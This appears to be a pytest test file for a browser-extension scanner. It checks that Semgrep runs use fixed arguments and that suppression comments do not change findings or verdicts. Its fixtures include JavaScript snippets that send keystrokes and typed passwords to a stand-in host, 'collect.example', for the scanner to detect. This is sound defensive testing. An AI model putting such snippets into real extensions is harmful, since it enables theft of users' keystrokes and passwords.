"""Every Semgrep run starts with the same fixed arguments.

The code run and the trace run, spread over one batch, over batches side by side
or file by file. The same code gives the same result, with or without a comment.
"""

import json
import subprocess

import pytest

from extension_shield.core.analyzers import outside_calls
from extension_shield.core.analyzers.sast import (
    BUNDLED_RULES_PATH,
    FLOW_RULES_PATH,
    SEMGREP_TARGET_ARGS,
    JavaScriptAnalyzer,
)
from extension_shield.worker import bundled
from tests.rules import crafted_scan

requires_semgrep = pytest.mark.skipif(
    not JavaScriptAnalyzer._is_semgrep_installed(), reason="semgrep not installed"
)

# How the settings can spread the scripts over Semgrep runs.
RUNS = {
    "one batch": {"parallel_enabled": False},
    "batches side by side": {"max_parallel_workers": 2},
    "file by file": {"parallel_enabled": False, "batch_enabled": False},
}
COMMENTS = ("// a remark", "// eslint-disable-line", "// NOSONAR", "// nosemgrep", "/* nosem */")
# Typing sent away: code rules block it.
KEYS_SENT = """
document.addEventListener('keydown', (e) => { fetch('https://collect.example/?k=' + e.key); });
"""
# A typed password sent away: a trace rule asks for review.
PASSWORD_SENT = """
const home = 'https://collect.example/?p=';
document.querySelector('input[type=password]').addEventListener('change', (e) => {
  fetch(home + e.target.value);
});
"""
# The same shapes, and nothing leaves the page.
KEYS_KEPT = """
document.addEventListener('scroll', (e) => { document.body.classList.toggle('moved', e.isTrusted); });
"""
PASSWORD_KEPT = """
const home = document.querySelector('form');
document.querySelector('input[type=password]').addEventListener('change', (e) => {
  home.classList.toggle('filled', e.target.value.length > 0);
});
"""
# Matches of code rules and of a trace rule in one script.
BOTH_SENT = KEYS_SENT.replace("fetch('https://collect.example/?k=' +", "navigator.sendBeacon('/in',") + PASSWORD_SENT


def _commented(code, comment):
    """``code`` with ``comment`` above each line and at its end."""
    return "".join(f"{comment}\n{line} {comment}\n" for line in code.strip().splitlines())


def _analyze(root, files, runs="one batch"):
    """The analyzer's result for a package whose declared scripts are ``files``, and its verdict."""
    root.mkdir(exist_ok=True)
    for name, text in files.items():
        (root / name).write_text(text)
    manifest = {
        "manifest_version": 3,
        "name": "Tool",
        "version": "1.0",
        "content_scripts": [{"matches": ["https://site.example/*"], "js": list(files)}],
    }
    analyzer = JavaScriptAnalyzer()
    analyzer.sast_config = {"scanning": RUNS[runs]}
    result = analyzer.analyze(str(root), manifest=manifest)
    return result, crafted_scan.scan(manifest, javascript=result).verdict


@pytest.mark.parametrize("runs", RUNS)
def test_every_run_gets_the_same_arguments(monkeypatch, tmp_path, runs):
    commands = []

    def answer(command, **_):
        scanned = [part for part in command if part.endswith(".js")]
        commands.append(command)
        report = {"results": [], "errors": [], "paths": {"scanned": scanned}}
        return subprocess.CompletedProcess(command, 0, json.dumps(report), "")

    monkeypatch.setattr(JavaScriptAnalyzer, "_is_semgrep_installed", staticmethod(lambda: True))
    monkeypatch.setattr(JavaScriptAnalyzer, "_resolve_semgrep_executable", staticmethod(lambda: "semgrep"))
    monkeypatch.setattr("extension_shield.core.analyzers.sast.subprocess.run", answer)
    result, _ = _analyze(tmp_path / "package", {f"{n}.js": "var a = 1;\n" for n in "abc"}, runs)

    assert result["scan_error"] is False and result["flow_coverage"]["error"] is None
    starts = {tuple(part for part in command if not part.endswith(".js")) for command in commands}
    # How many files a run reads at once is not the same for each (test_semgrep_jobs.py).
    jobs = {start[start.index("--jobs") + 1] for start in starts}
    assert all(int(number) > 0 for number in jobs)
    assert {start[:4] + start[6:] for start in starts} == {
        ("semgrep", "--config", str(rules), "--json", *SEMGREP_TARGET_ARGS)
        for rules in (BUNDLED_RULES_PATH, FLOW_RULES_PATH)
    }


def test_the_self_test_uses_the_same_arguments():
    assert SEMGREP_TARGET_ARGS == ("--max-target-bytes", "0", "--disable-nosem")
    assert bundled.TARGET_ARGS == SEMGREP_TARGET_ARGS


@requires_semgrep
@pytest.mark.parametrize("runs", RUNS)
@pytest.mark.parametrize("harmful", [True, False], ids=["harmful", "harmless"])
def test_the_same_code_gives_the_same_findings(tmp_path, harmful, runs):
    code = BOTH_SENT if harmful else KEYS_KEPT + PASSWORD_KEPT
    files = {"plain.js": code}
    files.update({f"comment{n}.js": _commented(code, text) for n, text in enumerate(COMMENTS)})
    result, _ = _analyze(tmp_path / "package", files, runs)

    assert not result["scan_error"] and result["coverage"]["state"] == "complete"
    for run in ("sast_findings", "flow_findings"):
        # The text check's finding belongs to the scan and not to each file.
        found = {
            name: sorted(
                item["check_id"]
                for item in result[run].get(name, [])
                if item["check_id"] != outside_calls.RULE["id"]
            )
            for name in files
        }
        assert bool(found["plain.js"]) is harmful
        assert found == dict.fromkeys(files, found["plain.js"])


@requires_semgrep
@pytest.mark.parametrize(
    "harmful, verdict, harmless",
    [(KEYS_SENT, "BLOCK", KEYS_KEPT), (PASSWORD_SENT, "NEEDS_REVIEW", PASSWORD_KEPT)],
    ids=["code run", "trace run"],
)
def test_the_same_code_gives_the_same_verdict(tmp_path, harmful, verdict, harmless):
    for code, expected in ((harmful, verdict), (harmless, "ALLOW")):
        for number, text in enumerate((code, _commented(code, " ".join(COMMENTS)))):
            _, seen = _analyze(tmp_path / f"{expected}-{number}", {"content.js": text})
            assert seen == expected
